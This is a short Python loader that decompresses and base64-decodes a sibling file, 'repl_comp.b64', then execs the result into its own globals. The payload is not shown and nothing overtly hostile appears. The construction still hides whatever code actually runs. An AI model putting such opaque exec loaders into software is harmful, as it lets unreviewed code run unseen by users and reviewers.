import base64
import pathlib
import zlib

_path = pathlib.Path(__file__).with_name("repl_comp.b64")
_data = _path.read_bytes()
try:
    _source = zlib.decompress(_data).decode("utf-8")
except Exception:
    _source = zlib.decompress(base64.b64decode(_data.strip())).decode("utf-8")
exec(compile(_source, __file__, "exec"), globals())
